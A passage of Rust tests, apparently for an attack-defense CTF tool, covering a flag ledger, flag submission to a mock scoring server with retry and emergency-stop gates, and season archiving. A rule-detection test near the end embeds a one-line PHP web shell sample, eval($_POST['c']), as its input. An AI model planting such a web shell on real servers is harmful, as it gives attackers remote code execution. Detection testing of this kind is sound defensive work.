                if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                    head_end = Some(pos + 4);
                    break;
                }
                if raw.len() > 1 << 20 {
                    break;
                }
            }
            let head_len = head_end.unwrap_or(raw.len());
            let head = String::from_utf8_lossy(&raw[..head_len]).to_ascii_lowercase();
            let clen = head
                .lines()
                .find_map(|l| l.strip_prefix("content-length:"))
                .and_then(|v| v.trim().parse::<usize>().ok())
                .unwrap_or(0);
            while raw.len() < head_len + clen {
                match s.read(&mut buf) {
                    Ok(0) => break,
                    Ok(k) => raw.extend_from_slice(&buf[..k]),
                    Err(_) => break,
                }
            }
            n += 1;
            on_request(n);
            let _ = tx.send(String::from_utf8_lossy(&raw).into_owned());
            let _ =
                s.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok");
            let _ = s.flush();
        }
    });
    (addr, rx)
}

fn noop_on_request(_: usize) {}

/// 台账全量行（first_seen 序——与引擎提交批的取用序同源）。
fn flag_rows(engine: &Engine) -> Vec<serde_json::Value> {
    engine.flag_list(None).unwrap()["flags"]
        .as_array()
        .cloned()
        .unwrap_or_default()
}

/// 台账里按 flag_id 取行。
fn flag_row(engine: &Engine, flag_id: &str) -> serde_json::Value {
    flag_rows(engine)
        .into_iter()
        .find(|f| f["flag_id"] == flag_id)
        .unwrap_or_else(|| panic!("台账缺 {flag_id}"))
}

fn flag_ids(engine: &Engine) -> Vec<String> {
    flag_rows(engine)
        .iter()
        .map(|f| f["flag_id"].as_str().unwrap().to_string())
        .collect()
}

/// 直写 flag 状态（造平台裁定终态条目——本批无回填动作，测试侧模拟
/// 人工回填）。
fn write_flag_state(env: &TestEnv, flag_id: &str, state: &str) {
    let path = paths_of(env).flags_dir().join(format!("{flag_id}.json"));
    let mut v = read_json(&path);
    v["state"] = serde_json::json!(state);
    std::fs::write(&path, v.to_string()).unwrap();
}

/// 收割登记：缺省当前目标 + trim + 去重（同目标同内容不另立新条——
/// 他目标同内容是另一条）+ 域校验 + 台账过滤/计数 + 赛后闸与 estop
/// 都不罩（零调度零网络的台账登记——赛后复盘补录是设计内场景）。
#[test]
fn flag_add_dedup_list_and_gates() {
    let env = make_env(None);
    let estop = Arc::new(AtomicBool::new(false));
    let engine = engine_with(&env, None, Some(fake_secret_get), estop.clone());

    let f1 = engine
        .flag_add(None, " flag{alpha} ", Some(" R1 "))
        .unwrap();
    assert_eq!(f1["state"], "pending");
    assert_eq!(f1["content"], "flag{alpha}", "trim 落盘");
    assert_eq!(f1["target_id"], "local", "缺省当前目标（本机）");
    assert_eq!(f1["round"], "R1");
    assert_eq!(f1["attempts"], 0);
    assert_eq!(f1["last_error"], serde_json::Value::Null);
    assert_eq!(f1["channel_at_ms"], serde_json::Value::Null);
    assert!(f1["flag_id"].as_str().unwrap().starts_with("flg-"));

    let e = engine.flag_add(None, "flag{alpha}", None).unwrap_err();
    assert!(e.contains("重复收割"), "同目标同内容去重: {e}");
    assert!(
        e.contains(f1["flag_id"].as_str().unwrap()),
        "指回原条目: {e}"
    );

    let t = engine.target_add("TeamA", "10.0.0.9").unwrap();
    let f2 = engine
        .flag_add(Some(&t.target_id), "flag{alpha}", None)
        .unwrap();
    assert_ne!(f2["flag_id"], f1["flag_id"], "他目标同内容 = 另一条");
    assert_eq!(f2["target_id"], serde_json::json!(t.target_id));
    assert_eq!(f2["round"], serde_json::Value::Null, "round 缺省 = 无");

    // 空白 round 等价缺席。
    let f2b = engine
        .flag_add(Some(&t.target_id), "flag{blank-round}", Some("  "))
        .unwrap();
    assert_eq!(f2b["round"], serde_json::Value::Null);

    let e = engine.flag_add(None, "   ", None).unwrap_err();
    assert!(e.contains("content 不能为空"), "{e}");
    let e = engine.flag_add(None, &"x".repeat(257), None).unwrap_err();
    assert!(e.contains("content 超帽"), "{e}");
    let e = engine
        .flag_add(None, "f", Some(&"r".repeat(33)))
        .unwrap_err();
    assert!(e.contains("round 超帽"), "{e}");
    let e = engine.flag_add(Some("tgt-nope"), "f", None).unwrap_err();
    assert!(e.contains("目标不存在"), "{e}");
    // 移除是终态——不带新工作产物。
    let gone = engine.target_add("TeamGone", "10.0.0.10").unwrap();
    engine.target_remove(gone.target_id.as_str()).unwrap();
    let e = engine
        .flag_add(Some(gone.target_id.as_str()), "f", None)
        .unwrap_err();
    assert!(e.contains("目标已移除"), "{e}");

    let all = engine.flag_list(None).unwrap();
    assert_eq!(all["flags"].as_array().unwrap().len(), 3);
    assert_eq!(all["counts"]["pending"], 3);
    let only = engine.flag_list(Some(&t.target_id)).unwrap();
    assert_eq!(only["flags"].as_array().unwrap().len(), 2);
    assert!(
        only["flags"]
            .as_array()
            .unwrap()
            .iter()
            .all(|f| f["target_id"] == serde_json::json!(t.target_id))
    );
    assert_eq!(only["counts"]["pending"], 2);
    assert!(
        engine.flag_list(Some("tgt-nope")).is_err(),
        "过滤目标须在册"
    );

    // 赛后 + estop 下照常登记（台账登记不是调度动作）。
    engine.dataset_init(Some("s1"), None).unwrap();
    engine.dataset_archive().unwrap();
    estop.store(true, Ordering::SeqCst);
    let f3 = engine.flag_add(None, "flag{postmatch}", None).unwrap();
    assert_eq!(f3["state"], "pending");
}

/// 提交闸（通道未配置 / estop / 赛后）+ 传输失败重试帽：attempts 累计、
/// 帽耗尽 → failed 终态 + key_event；缺省批不再带 failed（pending 一键）；
/// 显式点名可重提（网络恢复后 failed → submitted）；平台已收单/终态条目
/// 不重复提交。
#[test]
fn flag_submit_gates_transport_retry_cap_and_explicit_retry() {
    let env = make_env(None);
    let estop = Arc::new(AtomicBool::new(false));
    let engine = engine_with(&env, None, Some(fake_secret_get), estop.clone());

    let e = engine.flag_submit(None).unwrap_err();
    assert!(e.contains("提交通道未配置"), "{e}");

    let port = dead_port();
    let body = r#"{"flag":"{flag}"}"#;
    engine
        .channel_set(
            &format!("http://127.0.0.1:{port}/submit"),
            None,
            BTreeMap::new(),
            body,
            "",
            0,
            false,
        )
        .unwrap();

    let f = engine.flag_add(None, "flag{retry}", None).unwrap();
    let id = f["flag_id"].as_str().unwrap().to_string();

    estop.store(true, Ordering::SeqCst);
    let e = engine.flag_submit(None).unwrap_err();
    assert!(e.contains("急停冻结中"), "{e}");
    assert_eq!(flag_row(&engine, &id)["attempts"], 0, "冻结拒不动台账");
    estop.store(false, Ordering::SeqCst);

    // 三次传输失败：前两次留在 pending，第三次帽耗尽转 failed。
    for n in 1..=3u64 {
        let r = engine.flag_submit(None).unwrap();
        assert_eq!(r["failed"], 1, "{r}");
        assert_eq!(r["submitted"], 0);
        assert_eq!(r["parked"], false);
        assert_eq!(r["items"][0]["attempts"], n);
        assert!(
            r["items"][0]["error"]
                .as_str()
                .is_some_and(|s| !s.is_empty())
        );
        let row = flag_row(&engine, &id);
        assert_eq!(row["attempts"], n);
        assert_eq!(row["state"], if n < 3 { "pending" } else { "failed" });
        assert!(
            row["last_error"].as_str().is_some_and(|s| !s.is_empty()),
            "失败原因入账: {row}"
        );
        assert_eq!(
            row["channel_at_ms"],
            serde_json::Value::Null,
            "未收单无时间"
        );
    }
    let events = read_event_lines(&env);
    let failed: Vec<&serde_json::Value> = events
        .iter()
        .filter(|e| e["type"] == "flag.submit_failed")
        .collect();
    assert_eq!(failed.len(), 1, "帽耗尽事件恰一条（前两次未耗尽不发）");
    assert_eq!(failed[0]["payload"]["flag_id"], id.as_str());
    assert_eq!(failed[0]["payload"]["attempts"], 3);
    assert_eq!(failed[0]["target_id"], "local");
    assert!(failed[0]["seq"].as_u64().is_some());
    assert!(failed[0]["ts_ms"].as_u64().is_some());
    assert!(
        events.iter().all(|e| e["type"] != "flag.submitted"),
        "传输失败不产生收单事件"
    );

    // 缺省批不带 failed（pending 一键）。
    let r = engine.flag_submit(None).unwrap();
    assert_eq!(r["submitted"], 0);
    assert_eq!(r["failed"], 0);
    assert_eq!(r["parked"], false);
    assert!(r["items"].as_array().unwrap().is_empty());
    assert!(r["note"].as_str().unwrap().contains("无可提交"), "{r}");

    // 显式点名重提：仍失败 → attempts 续计（4）。
    let r2 = engine.flag_submit(Some(std::slice::from_ref(&id))).unwrap();
    assert_eq!(r2["failed"], 1, "显式点名重提仍失败（死口）");
    assert_eq!(r2["items"][0]["attempts"], 4);
    assert_eq!(flag_row(&engine, &id)["state"], "failed");

    // 网络恢复后显式重提：failed → submitted（attempts 史保留，失败原因
    // 清除，收单时间落账）。
    let (addr, rx) = spawn_score_server(noop_on_request);
    engine
        .channel_set(
            &format!("http://{addr}/submit"),
            None,
            BTreeMap::new(),
            body,
            "",
            0,
            false,
        )
        .unwrap();
    let r3 = engine.flag_submit(Some(std::slice::from_ref(&id))).unwrap();
    assert_eq!(r3["submitted"], 1, "{r3}");
    assert_eq!(r3["failed"], 0);
    assert_eq!(r3["items"][0]["http_code"], 200);
    assert_eq!(r3["items"][0]["state"], "submitted");
    let req = rx.try_iter().next().expect("重提真发一单");
    assert!(
        req.contains(r#"{"flag":"flag{retry}"}"#),
        "body 占位符替换: {req}"
    );
    let row = flag_row(&engine, &id);
    assert_eq!(row["state"], "submitted");
    assert_eq!(row["attempts"], 4, "失败史不被成功抹掉");
    assert_eq!(
        row["last_error"],
        serde_json::Value::Null,
        "成功后清除失败原因"
    );
    assert!(row["channel_at_ms"].as_u64().is_some());
    let ok_events: Vec<serde_json::Value> = read_event_lines(&env)
        .into_iter()
        .filter(|e| e["type"] == "flag.submitted")
        .collect();
    assert_eq!(ok_events.len(), 1);
    assert_eq!(ok_events[0]["payload"]["http_code"], 200);

    // 平台已收单条目不重复提交（缺省批不带 + 显式点名拒）。
    let r4 = engine.flag_submit(None).unwrap();
    assert_eq!(r4["submitted"], 0);
    assert!(rx.try_iter().next().is_none(), "不得重复提交");
    let e = engine
        .flag_submit(Some(std::slice::from_ref(&id)))
        .unwrap_err();
    assert!(e.contains("不可提交"), "{e}");
    assert!(e.contains("state=submitted"), "{e}");

    // 平台裁定终态同理拒；不存在 / 移除目标的条目诚实报。
    let s = engine.flag_add(None, "flag{done}", None).unwrap();
    let sid = s["flag_id"].as_str().unwrap().to_string();
    write_flag_state(&env, &sid, "accepted");
    let e = engine
        .flag_submit(Some(std::slice::from_ref(&sid)))
        .unwrap_err();
    assert!(e.contains("state=accepted"), "{e}");
    let e = engine
        .flag_submit(Some(&["flg-nope".to_string()]))
        .unwrap_err();
    assert!(e.contains("得分物不存在"), "{e}");

    // 赛后闸罩提交（调度类网络动作）。
    engine.dataset_init(Some("s1"), None).unwrap();
    engine.dataset_archive().unwrap();
    let e = engine.flag_submit(None).unwrap_err();
    assert!(e.contains("赛后"), "{e}");
}

/// 提交真链路：loopback 计分端点收单——body/url 占位符替换面、方法大写
/// 归一、凭据一次取回全批共用、台账转 submitted + 收单时间 + 事件；
/// 已收单条目不被重复提交（缺省批二次调用零请求、零 vault 往返）。
#[test]
fn flag_submit_real_http_renders_placeholders_and_marks_submitted() {
    let env = make_env(None);
    let estop = Arc::new(AtomicBool::new(false));
    let engine = engine_with(&env, None, Some(fake_secret_counted), estop.clone());
    let (addr, rx) = spawn_score_server(noop_on_request);
    TOKEN_CALLS.store(0, Ordering::SeqCst);

    let saved = engine
        .channel_set(
            &format!("http://{addr}/submit?target={{target}}"),
            Some("post"),
            BTreeMap::from([("Content-Type".to_string(), "application/json".to_string())]),
            r#"{"flag":"{flag}","token":"{token}"}"#,
            "plugin/plugin_gouchen/platform_token",
            0,
            false,
        )
        .unwrap();
    assert_eq!(saved["saved"], true);
    assert_eq!(saved["channel"]["method"], "POST", "方法大写归一");
    assert_eq!(
        saved["channel"]["vault_alias"],
        "plugin/plugin_gouchen/platform_token"
    );

    engine.flag_add(None, "flag{one}", Some("R1")).unwrap();
    engine.flag_add(None, "flag{two}", None).unwrap();
    let mut ids = flag_ids(&engine);
    assert_eq!(ids.len(), 2);
    ids.sort();

    let r = engine.flag_submit(None).unwrap();
    assert_eq!(r["submitted"], 2, "{r}");
    assert_eq!(r["failed"], 0);
    assert_eq!(r["parked"], false);
    assert_eq!(r["items"][0]["http_code"], 200);
    assert_eq!(
        TOKEN_CALLS.load(Ordering::SeqCst),
        1,
        "凭据一次取回全批共用"
    );

    let mut reqs: Vec<String> = rx.try_iter().collect();
    reqs.sort();
    assert_eq!(reqs.len(), 2);
    for (req, content) in reqs.iter().zip(["flag{one}", "flag{two}"]) {
        assert!(
            req.starts_with("POST /submit?target=local HTTP/1.1"),
            "请求行（方法/路径/查询串占位符）: {req}"
        );
        assert!(
            req.to_ascii_lowercase()
                .contains("content-type: application/json"),
            "自定义头随请求: {req}"
        );
        assert_eq!(
            req.trim_end().lines().last().unwrap(),
            format!(r#"{{"flag":"{content}","token":"TOKEN-VALUE"}}"#),
            "body 占位符替换"
        );
    }

    for id in &ids {
        let row = flag_row(&engine, id);
        assert_eq!(row["state"], "submitted");
        assert!(row["channel_at_ms"].as_u64().is_some(), "收单时间");
        assert_eq!(row["last_error"], serde_json::Value::Null);
        assert_eq!(row["attempts"], 0);
    }
    assert_eq!(
        engine.flag_list(None).unwrap()["counts"]["submitted"],
        2,
        "台账计数随状态转移"
    );
    let events = read_event_lines(&env);
    let ok: Vec<&serde_json::Value> = events
        .iter()
        .filter(|e| e["type"] == "flag.submitted")
        .collect();
    assert_eq!(ok.len(), 2, "每条收单一个事件");
    let mut ev_ids: Vec<&str> = ok
        .iter()
        .filter_map(|e| e["payload"]["flag_id"].as_str())
        .collect();
    ev_ids.sort_unstable();
    let want: Vec<&str> = ids.iter().map(String::as_str).collect();
    assert_eq!(ev_ids, want);
    assert!(
        ok.iter()
            .all(|e| e["payload"]["http_code"] == 200 && e["target_id"] == "local")
    );

    // 已收单不重复提交：缺省批二次调用零网络、零 vault 往返。
    let r2 = engine.flag_submit(None).unwrap();
    assert_eq!(r2["submitted"], 0);
    assert!(r2["note"].as_str().unwrap().contains("无可提交"));
    assert!(rx.try_iter().next().is_none(), "不得有第三个请求");
    assert_eq!(TOKEN_CALLS.load(Ordering::SeqCst), 1, "空批不花 vault 往返");
}

/// estop 半途置位：已提交的不撤回，剩余条目停台账（parked=true 返回已
/// 完成部分；停车不是失败——attempts 不动）。确定性：端点收到第 1 单即
/// 置位（先于回话）。释放后剩余条目照常提交。
#[test]
fn flag_submit_estop_midbatch_parks_remaining() {
    let env = make_env(None);
    let estop = Arc::new(AtomicBool::new(false));
    let engine = engine_with(&env, None, Some(fake_secret_get), estop.clone());
    let estop_flag = estop.clone();
    let (addr, rx) = spawn_score_server(move |n| {
        if n == 1 {
            estop_flag.store(true, Ordering::SeqCst);
        }
    });
    engine
        .channel_set(
            &format!("http://{addr}/submit"),
            None,
            BTreeMap::new(),
            r#"{"flag":"{flag}"}"#,
            "",
            0,
            false,
        )
        .unwrap();
    engine.flag_add(None, "flag{first}", None).unwrap();
    engine.flag_add(None, "flag{second}", None).unwrap();
    engine.flag_add(None, "flag{third}", None).unwrap();
    let ids = flag_ids(&engine);
    assert_eq!(ids.len(), 3);

    let r = engine.flag_submit(None).unwrap();
    assert_eq!(r["submitted"], 1, "{r}");
    assert_eq!(r["failed"], 0);
    assert_eq!(r["parked"], true, "半途置位 → 停车");
    assert_eq!(r["items"].as_array().unwrap().len(), 1);
    assert_eq!(rx.try_iter().count(), 1, "只发了第一单");
    assert_eq!(
        flag_row(&engine, &ids[0])["state"],
        "submitted",
        "已提交不撤回"
    );
    for rest in &ids[1..] {
        let row = flag_row(&engine, rest);
        assert_eq!(row["state"], "pending", "剩余停台账");
        assert_eq!(row["attempts"], 0, "停车不是失败");
        assert_eq!(row["channel_at_ms"], serde_json::Value::Null);
    }
    // 冻结期间显式点名也被入口闸拒。
    assert!(
        engine
            .flag_submit(Some(&ids[1..]))
            .unwrap_err()
            .contains("急停冻结中")
    );

    // 释放后剩余条目照常提交。
    estop.store(false, Ordering::SeqCst);
    let r2 = engine.flag_submit(None).unwrap();
    assert_eq!(r2["submitted"], 2, "{r2}");
    assert_eq!(r2["failed"], 0);
    assert_eq!(r2["parked"], false);
    assert_eq!(rx.try_iter().count(), 2);
    assert!(
        ids.iter()
            .all(|id| flag_row(&engine, id)["state"] == "submitted")
    );
}

/// 凭据取回失败：提交整批诚实拒（拿不到 token 提交出去的是占位符
/// 文本），台账零触碰零网络，凭据问题不计传输失败次数；自检则降级为
/// ok=false 注记（自检的职责是暴露通道问题，不硬炸）。
#[test]
fn flag_submit_vault_failure_rejects_batch_and_selfcheck_degrades() {
    let env = make_env(None);
    let estop = Arc::new(AtomicBool::new(false));
    let engine = engine_with(&env, None, Some(fake_secret_get), estop.clone());
    let (addr, rx) = spawn_score_server(noop_on_request);
    engine
        .channel_set(
            &format!("http://{addr}/submit"),
            None,
            BTreeMap::new(),
            r#"{"flag":"{flag}","token":"{token}"}"#,
            "plugin/plugin_gouchen/nope-missing",
            0,
            false,
        )
        .unwrap();
    engine.flag_add(None, "flag{x}", None).unwrap();
    let id = flag_ids(&engine)[0].clone();

    let e = engine.flag_submit(None).unwrap_err();
    assert!(e.contains("别名不存在"), "{e}");
    assert!(rx.try_iter().next().is_none(), "零网络");
    let row = flag_row(&engine, &id);
    assert_eq!(row["state"], "pending");
    assert_eq!(row["attempts"], 0, "凭据问题不计传输失败次数");

    let r = engine.channel_test().unwrap();
    assert_eq!(r["tested"], true);
    assert_eq!(r["report"]["ok"], false, "自检降级不硬炸");
    assert!(
        r["report"]["note"].as_str().unwrap().contains("别名不存在"),
        "{r}"
    );
    assert_eq!(r["channel"]["selfcheck_ok"], false, "失败结论照写回");
    assert!(rx.try_iter().next().is_none());

    // 保存即自检同理降级（配置已保存——别名问题在自检结论里暴露）。
    let r = engine
        .channel_set(
            &format!("http://{addr}/submit"),
            None,
            BTreeMap::new(),
            r#"{"flag":"{flag}"}"#,
            "plugin/plugin_gouchen/still-missing",
            0,
            true,
        )
        .unwrap();
    assert_eq!(r["saved"], true);
    assert_eq!(r["selfcheck"]["ok"], false, "{r}");
    assert!(
        r["selfcheck"]["note"]
            .as_str()
            .unwrap()
            .contains("别名不存在")
    );
    assert!(rx.try_iter().next().is_none());
}

/// channel_set 校验面（url 形态/长度/{flag} 占位符/方法白名单/头数/模板
/// 帽/命名空间前缀/超时帽——逐项文案钉死，拒在正确的那一道闸上）+
/// 拒绝路径不落配置 + 首尾空白 trim + 重配重置自检史 + 保存即自检
/// （含被闸注记与空 url 注记）+ 清配置。
#[test]
fn channel_set_validation_clear_reset_and_selfcheck_submit() {
    let env = make_env(None);
    let estop = Arc::new(AtomicBool::new(false));
    let engine = engine_with(&env, None, Some(fake_secret_get), estop.clone());
    let (addr, rx) = spawn_score_server(noop_on_request);
    let ok_body = r#"{"flag":"{flag}"}"#;
    let set = |url: &str, method: Option<&str>, body: &str, alias: &str, t: u64| {
        engine.channel_set(url, method, BTreeMap::new(), body, alias, t, false)
    };

    let long_url = format!("http://h/{}", "p".repeat(520));
    let long_body = "x".repeat(crate::model::CHANNEL_BODY_CHARS_CAP + 1);
    let cases: [(&str, &str, &str, &str, u64, &str); 9] = [
        (
            "ftp://h/s",
            "POST",
            ok_body,
            "",
            0,
            "url 必须是 http(s) 形态",
        ),
        ("http://h/s", "POST", "", "", 0, "{flag} 占位符"),
        (long_url.as_str(), "POST", ok_body, "", 0, "url 超帽"),
        (
            "http://h/s?f={flag}",
            "FETCH",
            ok_body,
            "",
            0,
            "method 非法",
        ),
        (
            "http://h/s?f={flag}",
            "POST",
            ok_body,
            "token",
            0,
            "命名空间前缀",
        ),
        (
            "http://h/s?f={flag}",
            "POST",
            ok_body,
            "plugin/other/x",
            0,
            "命名空间前缀",
        ),
        (
            "http://h/s?f={flag}",
            "POST",
            ok_body,
            "plugin/plugin_gouchen/",
            0,
            "命名空间前缀",
        ),
        (
            "http://h/s?f={flag}",
            "POST",
            ok_body,
            "",
            61,
            "timeout_secs 超帽",
        ),
        (
            "http://h/s?f={flag}",
            "POST",
            long_body.as_str(),
            "",
            0,
            "body_template 超帽",
        ),
    ];
    for (url, m, body, alias, t, want) in cases {
        let e = set(url, Some(m), body, alias, t).unwrap_err();
        assert!(e.contains(want), "应拒于「{want}」: {e}");
    }
    let mut many = BTreeMap::new();
    for i in 0..=crate::model::ENTRY_HEADERS_CAP {
        many.insert(format!("h{i}"), "v".to_string());
    }
    let e = engine
        .channel_set("http://h/s?f={flag}", None, many, ok_body, "", 0, false)
        .unwrap_err();
    assert!(e.contains("headers 键数超帽"), "{e}");
    let g0 = engine.channel_get().unwrap();
    assert_eq!(g0["channel"]["configured"], false, "拒绝路径不落配置");
    assert_eq!(g0["channel"]["url"], "");

    // 合法保存（首尾空白 trim；方法小写归一；超时 0 = 缺省）+ 保存即自检
    // （真发金丝雀——凭据取回走假槽）。
    let r = engine
        .channel_set(
            &format!("  http://{addr}/submit  "),
            Some("post"),
            BTreeMap::new(),
            ok_body,
            " plugin/plugin_gouchen/platform_token ",
            0,
            true,
        )
        .unwrap();
    assert_eq!(r["saved"], true);
    assert_eq!(
        r["channel"]["url"],
        format!("http://{addr}/submit"),
        "url trim"
    );
    assert_eq!(r["channel"]["method"], "POST");
    assert_eq!(
        r["channel"]["vault_alias"], "plugin/plugin_gouchen/platform_token",
        "别名 trim"
    );
    assert_eq!(r["selfcheck"]["ok"], true, "{r}");
    assert_eq!(r["selfcheck"]["http_code"], 200);
    assert!(r["selfcheck"]["latency_ms"].as_u64().is_some());
    let req = rx.try_iter().next().expect("自检真发一单");
    assert!(req.contains("GOUCHEN_SELFCHECK_"), "金丝雀内容: {req}");
    assert!(
        req.starts_with("POST /submit HTTP/1.1"),
        "金丝雀目标是 selfcheck 不落 url 查询串: {req}"
    );
    assert!(flag_rows(&engine).is_empty(), "金丝雀不是得分物——台账未动");
    assert!(read_event_lines(&env).is_empty(), "自检不产关键事件");
    let g = engine.channel_get().unwrap();
    assert_eq!(g["channel"]["configured"], true);
    assert_eq!(g["channel"]["selfcheck_ok"], true);
    assert!(g["channel"]["selfcheck_at_ms"].as_u64().is_some());
    assert!(
        g["channel"]["selfcheck_note"]
            .as_str()
            .is_some_and(|s| s.contains("200"))
    );
    assert_eq!(
        g["channel"]["effective_timeout_secs"],
        crate::model::CHANNEL_TIMEOUT_SECS_DEFAULT
    );

    // 配置变更重置自检史（旧结论对新配置不作数）；超时透传。
    let r = engine
        .channel_set(
            "http://h/other?f={flag}",
            Some("get"),
            BTreeMap::new(),
            "",
            "",
            30,
            false,
        )
        .unwrap();
    assert_eq!(r["channel"]["method"], "GET");
    assert_eq!(r["channel"]["body_template"], "");
    assert_eq!(r["channel"]["selfcheck_ok"], serde_json::Value::Null);
    assert_eq!(r["channel"]["selfcheck_at_ms"], serde_json::Value::Null);
    assert_eq!(r["channel"]["selfcheck_note"], serde_json::Value::Null);
    assert!(r.get("selfcheck").is_none(), "未请求自检不出自检块");
    let g = engine.channel_get().unwrap();
    assert_eq!(g["channel"]["effective_timeout_secs"], 30);
    assert_eq!(g["channel"]["vault_alias"], "", "重配不带别名 = 清凭据");

    // 被闸（estop）：配置已保存 + 自检注记（闸只罩网络动作不吞配置）。
    estop.store(true, Ordering::SeqCst);
    let r = engine
        .channel_set(
            &format!("http://{addr}/submit"),
            None,
            BTreeMap::new(),
            ok_body,
            "",
            0,
            true,
        )
        .unwrap();
    assert_eq!(r["saved"], true, "配置写不受 estop");
    let blocked = r["selfcheck_blocked"].as_str().expect("被闸注记");
    assert!(blocked.contains("自检未执行"), "{r}");
    assert!(r.get("selfcheck").is_none());
    assert!(rx.try_iter().next().is_none(), "被闸不发单");
    let g = engine.channel_get().unwrap();
    assert_eq!(g["channel"]["configured"], true, "被闸不回滚配置");
    assert_eq!(
        g["channel"]["selfcheck_ok"],
        serde_json::Value::Null,
        "未测无结论"
    );

    // 清配置 + 自检请求 = 诚实注记（不拿空 url 真发）；清配置不带自检史。
    let r = engine
        .channel_set("", None, BTreeMap::new(), "", "", 0, true)
        .unwrap();
    assert_eq!(r["saved"], true);
    let blocked = r["selfcheck_blocked"].as_str().expect("空 url 注记");
    assert!(blocked.contains("无可自检"), "{r}");
    let g = engine.channel_get().unwrap();
    assert_eq!(g["channel"]["configured"], false, "url 空 = 未配置");
    assert_eq!(g["channel"]["selfcheck_ok"], serde_json::Value::Null);
    assert_eq!(g["channel"]["selfcheck_at_ms"], serde_json::Value::Null);
    assert!(rx.try_iter().next().is_none());

    // 赛后闸同理：配置写放行、自检被闸注记。
    estop.store(false, Ordering::SeqCst);
    engine.dataset_init(Some("s1"), None).unwrap();
    engine.dataset_archive().unwrap();
    let r = engine
        .channel_set(
            &format!("http://{addr}/submit"),
            None,
            BTreeMap::new(),
            ok_body,
            "",
            0,
            true,
        )
        .unwrap();
    assert_eq!(r["saved"], true, "赛前/赛后备赛配置通道放行");
    assert!(r["selfcheck_blocked"].as_str().is_some(), "{r}");
    assert!(rx.try_iter().next().is_none());
}

/// channel_test 自检：未配置拒 / estop 罩 / 传输失败写回 ok=false 与
/// 原因 / 赛后闸罩。
#[test]
fn channel_test_gates_and_transport_failure() {
    let env = make_env(None);
    let estop = Arc::new(AtomicBool::new(false));
    let engine = engine_with(&env, None, Some(fake_secret_get), estop.clone());

    let e = engine.channel_test().unwrap_err();
    assert!(e.contains("提交通道未配置"), "{e}");

    let port = dead_port();
    engine
        .channel_set(
            &format!("http://127.0.0.1:{port}/submit"),
            None,
            BTreeMap::new(),
            r#"{"flag":"{flag}"}"#,
            "",
            0,
            false,
        )
        .unwrap();
    estop.store(true, Ordering::SeqCst);
    assert!(engine.channel_test().unwrap_err().contains("急停冻结中"));
    estop.store(false, Ordering::SeqCst);

    let r = engine.channel_test().unwrap();
    assert_eq!(r["tested"], true);
    assert_eq!(r["report"]["ok"], false, "传输失败 = ok=false");
    assert!(
        r["report"]["note"].as_str().is_some_and(|s| !s.is_empty()),
        "失败原因: {r}"
    );
    assert_eq!(r["channel"]["selfcheck_ok"], false);
    assert!(r["channel"]["selfcheck_at_ms"].as_u64().is_some());
    assert!(r["channel"]["selfcheck_note"].as_str().is_some());
    // channel_get 读面给出同一份写回。
    let g = engine.channel_get().unwrap();
    assert_eq!(g["channel"]["selfcheck_ok"], false);
    assert_eq!(
        g["channel"]["selfcheck_note"],
        r["channel"]["selfcheck_note"]
    );
    assert!(read_event_lines(&env).is_empty(), "自检不产关键事件");

    // 赛后闸罩自检（真网络动作）。
    engine.dataset_init(Some("s1"), None).unwrap();
    engine.dataset_archive().unwrap();
    let e = engine.channel_test().unwrap_err();
    assert!(e.contains("赛后"), "{e}");
}

/// 通道随赛季归档：开赛初始化把旧 attack 树（含 channel.json 与 flags/）
/// 整体移入归档区——新赛季必须显式重配提交目标（旧平台地址与凭据别名
/// 不被静默沿用，新赛季得分物不会提交到上一场的平台）。
#[test]
fn channel_and_flags_archive_with_season() {
    let env = make_env(None);
    let estop = Arc::new(AtomicBool::new(false));
    let engine = engine_with(&env, None, Some(fake_secret_get), estop.clone());
    let (addr, _rx) = spawn_score_server(noop_on_request);
    engine
        .channel_set(
            &format!("http://{addr}/submit"),
            None,
            BTreeMap::new(),
            r#"{"flag":"{flag}"}"#,
            "plugin/plugin_gouchen/platform_token",
            0,
            false,
        )
        .unwrap();
    engine.flag_add(None, "flag{season1}", None).unwrap();
    let old_flag = flag_ids(&engine)[0].clone();

    engine.dataset_init(Some("season-2"), None).unwrap();

    let g = engine.channel_get().unwrap();
    assert_eq!(g["channel"]["configured"], false, "新赛季通道清空");
    assert!(g["channel"]["vault_alias"].as_str().unwrap().is_empty());
    assert!(!paths_of(&env).channel_file().exists(), "新树无旧通道文件");
    let e = engine.flag_submit(None).unwrap_err();
    assert!(e.contains("提交通道未配置"), "{e}");
    assert!(flag_rows(&engine).is_empty(), "旧赛季得分物不进新赛季台账");
    let f = engine.flag_add(None, "flag{season2}", None).unwrap();
    assert_eq!(f["state"], "pending", "新赛季台账照常可用");

    // 归档副本留档（通道配置 + 得分物 + 自检字段原样）。
    let stamps = archive_stamps(&env);
    assert_eq!(stamps.len(), 1);
    let slot = paths_of(&env).archives_dir().join(stamps[0].to_string());
    let archived_channel = read_json(&slot.join("channel.json"));
    assert_eq!(archived_channel["url"], format!("http://{addr}/submit"));
    assert_eq!(
        archived_channel["vault_alias"],
        "plugin/plugin_gouchen/platform_token"
    );
    let archived_flag = read_json(&slot.join("flags").join(format!("{old_flag}.json")));
    assert_eq!(archived_flag["content"], "flag{season1}");
    assert!(f["flag_id"] != old_flag.as_str());
}

/// 规则试跑：当前合并集命中（证据行号 + 片段）/ 无命中 / 空白草案 =
/// 缺席语义 / 草案单文件试配（content_literal + path_prefix 以占位 rel
/// 试配、非内容型无证据）/ 草案非法 loud / 样本与草案帽 / 不落议题不落
/// 事件。
#[test]
fn rule_test_current_draft_evidence_and_caps() {
    let env = make_env(None);
    let engine = engine_with(&env, None, None, no_estop());

    // 当前合并集：强信号命中 + 证据（行号 1 基、片段自命中点起）。
    let sample = "<?php\neval($_POST['c']);\n?>";
    let r = engine.rule_test(None, sample).unwrap();
    assert_eq!(r["source"], "current");
    assert_eq!(r["total_rules"], 3, "{r}");
    assert_eq!(r["hit_count"], 1);
    assert_eq!(r["hits"][0]["rule_id"], "s-eval-request");
    assert_eq!(r["hits"][0]["layer"], "strong");
    assert_eq!(r["hits"][0]["suggestion"], "probe");
    assert_eq!(r["hits"][0]["evidence"]["line"], 2);
    assert!(
        r["hits"][0]["evidence"]["snippet"]
            .as_str()
            .unwrap()
            .contains("eval($_POST['c'])"),
        "{}",
        r["hits"][0]
    );
    assert_eq!(r["sample_md5"], crate::model::md5_hex(sample.as_bytes()));

    // 无命中；空白 rules_json = 缺席语义（当前集）。
    let r = engine.rule_test(None, "hello world").unwrap();
    assert_eq!(r["hit_count"], 0);
